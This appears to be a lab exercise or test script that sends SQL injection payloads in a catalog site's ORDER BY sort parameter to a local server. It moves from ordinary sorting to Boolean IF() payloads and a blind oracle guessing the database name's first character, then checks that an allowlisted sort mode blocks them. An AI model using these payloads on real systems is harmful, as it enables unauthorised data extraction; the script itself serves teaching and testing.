#!/bin/sh
# Three-level external player path for SQL injection in the catalog ORDER BY context.
set -eu
BASE_URL="${BASE_URL:-http://127.0.0.1:18080}"

first_product_id() {
  html="$1"
  printf '%s' "$html" | grep -o 'href="/product.php?id=[0-9]*"' | head -n 1 | sed 's/.*id=//; s/"$//'
}

echo 'Beginner: observe ordinary catalog sorting'
price_order="$(curl --fail --silent --show-error --get --data-urlencode 'sort=price ASC' "$BASE_URL/")"
test "$(first_product_id "$price_order")" = 5

echo 'Intermediate: use a Boolean expression to reverse the result order'
true_order="$(curl --fail --silent --show-error --get --data-urlencode 'sort=IF(1=1,id,-id)' "$BASE_URL/")"
false_order="$(curl --fail --silent --show-error --get --data-urlencode 'sort=IF(1=0,id,-id)' "$BASE_URL/")"
test "$(first_product_id "$true_order")" = 1
test "$(first_product_id "$false_order")" = 6

echo 'Advanced: infer one database-name character from the order oracle'
matching="$(curl --fail --silent --show-error --get --data-urlencode "sort=IF(SUBSTRING(DATABASE(),1,1)='n',id,-id)" "$BASE_URL/")"
nonmatching="$(curl --fail --silent --show-error --get --data-urlencode "sort=IF(SUBSTRING(DATABASE(),1,1)='x',id,-id)" "$BASE_URL/")"
test "$(first_product_id "$matching")" = 1
test "$(first_product_id "$nonmatching")" = 6

echo 'Compare the allowlisted sorting path'
safe_order="$(curl --fail --silent --show-error --get \
  --data-urlencode 'sort=IF(1=0,id,-id)' --data-urlencode 'sort_mode=safe' "$BASE_URL/")"
test "$(first_product_id "$safe_order")" = 1
echo 'Catalog ORDER BY Boolean oracle confirmed over external HTTP.'
